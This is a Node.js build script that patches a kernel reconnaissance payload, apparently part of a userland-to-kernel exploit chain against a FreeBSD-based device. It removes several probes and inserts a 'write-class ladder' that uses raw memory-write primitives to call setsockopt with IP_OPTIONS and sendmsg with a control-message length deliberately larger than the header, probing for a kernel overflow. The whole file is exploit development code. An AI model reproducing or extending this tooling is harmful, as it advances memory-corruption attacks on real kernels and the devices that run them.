#!/usr/bin/env node
'use strict';
// O1 (brief 4 section 6): socket present -> Boot 8 = the P1 write-class
// ladder, benign-first: setsockopt(IP_OPTIONS) echo, then the
// sendmsg(msg_controllen > cmsg_len) canary pair. sys numbers: setsockopt
// 105 = core.js 0x69, sendmsg 133 = core.js 0x85, getsockopt 118 =
// core.js 0x76; IP_OPTIONS = 1 per FreeBSD netinet/in.h. FDs = PATCHED AT
// HARVEST from the v6c report (the sock4 ret = the fd). The kern10 block
// swaps out (banked across 8 boots, zero marginal info). Also dropped for
// the byte law: the fw translate (measured -1 x6), the disc probe (the
// regime settles via af666), cpusetA (EPERM x3), celladdr (display only),
// sock6 (the v6 column = redundant once the write-class boot is chosen).
const { finish, load, applyPatch, verify } = require('./_variantlib.js');
let src = load();
src = applyPatch(src, "  krecon_req(0, [], { kind: 'val', name: 'celladdr' }, native_context.targets.errno_fn);\n", "", 'drop celladdr');
src = applyPatch(src, "  krecon_req(SYSCALL.socket, [28, 2, 0], { kind: 'val', name: 'sock6' }); krecon_str();\n", "", 'drop sock6');
src = applyPatch(src, "  const fw_name = krecon_string_arg('kern.sdk_version');\n  const fw_mib = malloc(8);\n  const fw_xlen = malloc(8);\n  write64(fw_xlen, 0x70);\n  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'val', name: '' });\n", "", 'drop fw translate');
src = applyPatch(src, "  krecon_probe([99, 99], 'disc'); // absent node: ENOENT(2) under -errno\n  krecon_str();\n", "", 'drop disc');
src = applyPatch(src, "  const mask_a = malloc(0x80);\n  const rtp_buf = malloc(0x10);\n  krecon_req(SYSCALL.cpuset_getaffinity, [1, 2, -1, 0x80, mask_a], { kind: 'hex', name: 'cpusetA', buf: mask_a, len: 0x40 });\n", "  const rtp_buf = malloc(0x10);\n", 'drop cpusetA');
const kernOld = [
  '  const kern_nodes = [1, 2, 3, 4, 10, 20, 21, 22, 23, 24];',
  '  for (let i = 0; i < kern_nodes.length; i++) {',
  "    krecon_probe([1, kern_nodes[i]], 'kern' + kern_nodes[i]);",
  '    krecon_str();',
  '  }',
].join('\n');
const o1New = [
  "  // O1: P1 write-class ladder (P1_FD = the v6c sock4 ret, patched)",
  "  const P1_FD = 16; // sock4 fd, Boot 7-REDO harvest",
  '  const ctlbuf = malloc(0x40);',
  '  write32(ctlbuf, 0x2b); // a canary option length',
  "  krecon_req(SYSCALL.setsockopt, [P1_FD, 0, 1, ctlbuf, 4], { kind: 'val', name: 'ipopt_set' }); krecon_str();",
  '  const optlen = malloc(8);',
  '  write64(optlen, 0x40);',
  "  krecon_req(SYSCALL.getsockopt, [P1_FD, 0, 1, ctlbuf, optlen], { kind: 'val', name: 'ipopt_echo' }); krecon_str();",
  '  const cmsg = malloc(0x40);',
  '  write32(cmsg, 0x1c); write32(cmsg + 4, 41); write32(cmsg + 8, 4);',
  '  const mh = malloc(0x80);',
  '  write64(mh + 0x10, cmsg); write64(mh + 0x18, 0x20);',
  "  krecon_req(SYSCALL.sendmsg, [P1_FD, mh, 0], { kind: 'val', name: 'cmsg_canary' }); krecon_str();",
  '  write64(mh + 0x18, 0x28); // msg_controllen > cmsg_len by design',
  "  krecon_req(SYSCALL.sendmsg, [P1_FD, mh, 0], { kind: 'val', name: 'cmsg_over' }); krecon_str();",
].join('\n');
src = applyPatch(src, "  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });\n", "", 'drop osrelease');
src = applyPatch(src, kernOld, o1New, 'kern block -> O1');
finish(src.split('\n'));
verify();
